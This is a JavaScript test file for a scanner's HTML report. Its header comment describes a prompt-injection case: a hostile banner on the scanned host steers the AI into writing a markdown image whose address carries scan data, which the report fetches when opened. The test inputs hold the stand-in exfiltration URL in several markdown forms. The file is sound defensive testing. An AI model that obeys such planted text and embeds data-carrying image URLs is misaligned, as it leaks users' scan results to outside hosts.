// (gz) SECURITY, operator ruling 2026-12-14 ("the report fix: yes"): a markdown image in the AI text rendered as an <img>
// in scan_response_ai.html, so opening the report fetched the address the model wrote. Text from the scanned host reaches
// the prompt, so a hostile banner can steer the model to write an image address that carries scan data
// (`![x](https://example.com/p.png?d=secret)`, measured at Community b9a7840). The report has no CSP.
// Now every image in the AI text is rendered as text: its alt text and its address, so the reader sees what the model
// wrote, and nothing is fetched when the report opens. The address may still become an ordinary link (as any address the
// model writes does), which fetches only when the reader follows it.
// ORACLE: egressViolations (utils/executive_report.mjs), the deny-by-default predicate over serialised HTML, run on the
// whole report; each form must add no violation over a control report of plain text (the report's own <script> is in both).
// FOURTH QUADRANT FIRST: a markdown link still renders as a link, and raw <img> HTML in the AI text stays escaped text.
// CONTROLS, the other two HTML renderers with the same input: the admin raw report and the executive report escape it.
import test from 'node:test';
import assert from 'node:assert/strict';

import { buildHtmlReport } from '../utils/report_html.mjs';
import { buildAdminRawHtmlReport } from '../utils/raw_report_html.mjs';
import { egressViolations, renderExecutiveReport } from '../utils/executive_report.mjs';

const SECRET = 'https://example.com/p.png?d=secret';
const render = (md) => buildHtmlReport({ host: 'h', whenIso: '2026-12-14T00:00:00.000Z', model: 'm', md });
const imgTags = (html) => html.match(/<img\b[^>]*>/gi) ?? [];
const added = async (md) => {
  const base = egressViolations(await render('plain text'));
  return egressViolations(await render(md)).filter((v) => !base.includes(v));
};

const FORMS = [
  ['an inline image', `![chart](${SECRET})`, 'chart', SECRET],
  ['an inline image with a title', `![chart](${SECRET} "t")`, 'chart', SECRET],
  ['a reference-style image', `![chart][i]\n\n[i]: ${SECRET}`, 'chart', SECRET],
  ['an image inside a link', `[![chart](${SECRET})](https://example.com/)`, 'chart', SECRET],
  ['a scheme-relative address', '![chart](//example.com/p.png?d=secret)', 'chart', '//example.com/p.png?d=secret'],
  ['an http address', '![chart](http://example.com/p.png?d=secret)', 'chart', 'http://example.com/p.png?d=secret'],
  ['an empty alt text', `![](${SECRET})`, '', SECRET],
  ['an alt text holding markup (escaped)', `![<b>x</b>](${SECRET})`, '&lt;b&gt;x&lt;/b&gt;', SECRET],
  ['a data: image', '![dot](data:image/png;base64,iVBORw0KGgo=)', 'dot', 'data:image/png;base64,iVBORw0KGgo='],
];

test('(fourth quadrant, first) a markdown link still renders as a link; raw <img> HTML in the AI text stays escaped text', async () => {
  const html = await render('See [docs](https://example.com/docs) and <img src="https://example.com/raw.png">.');
  assert.match(html, /<a href="https:\/\/example\.com\/docs">docs<\/a>/);
  assert.deepEqual(imgTags(html), []);
  assert.match(html, /&lt;img src=/);
  assert.deepEqual(await added('See [docs](https://example.com/docs).'), [], 'a link fetches nothing when the report opens');
});

for (const [name, md, alt, address] of FORMS) {
  test(`(gz) ${name}: no <img> in the report, and the alt text and the address are shown as text`, async () => {
    const html = await render(md);
    assert.deepEqual(imgTags(html), [], 'no image element');
    assert.deepEqual(await added(md), [], 'the report adds no egress over the plain-text control');
    assert.ok(html.includes(`[image not loaded${alt ? `: ${alt}` : ''}]`), 'the alt text is shown');
    assert.ok(html.includes(address), 'the address is shown');
  });
}

test('(control) the admin raw report and the executive report escape the same input', async () => {
  const md = `![chart](${SECRET})`;
  const raw = await buildAdminRawHtmlReport({ host: 'h', whenIso: '2026-12-14T00:00:00.000Z', summary: md,
    services: [{ port: 21, protocol: 'tcp', service: 'ftp', program: 'Unknown', version: null, status: 'open', banner: md }] });
  assert.ok(raw.includes('![chart]('), 'positive control: the raw report carries the input as text');
  assert.deepEqual(imgTags(raw).filter((t) => t.includes('example.com')), []);
  const model = { runId: 'B', startedAt: '2026-12-14T00:00:00Z', finishedAt: '2026-12-14T01:00:00Z', tier: 'pro', ceVersion: '1.7.0', eeVersion: null,
    coverage: { requested: 1, written: 1, reachable: 1, missing: [], partial: false, incomplete: false },
    plugins: { ran: 1, skipped: 0, errored: 0, timedOut: 0, byHost: [] }, kev: { loaded: false, snapshot: null },
    findings: [{ host: 'h', severity: 'HIGH', title: md, detail: md, remediation: md, source: 'ai' }], hosts: ['h'] };
  const exec = renderExecutiveReport(model, {}, { renderedAt: new Date('2026-12-14T01:00:00Z') });
  assert.ok(exec.includes('![chart]('), 'positive control: the executive report carries the input as text');
  assert.deepEqual(imgTags(exec).filter((t) => t.includes('example.com')), []);
  assert.deepEqual(egressViolations(exec).filter((v) => v.includes('example.com')), []);
});
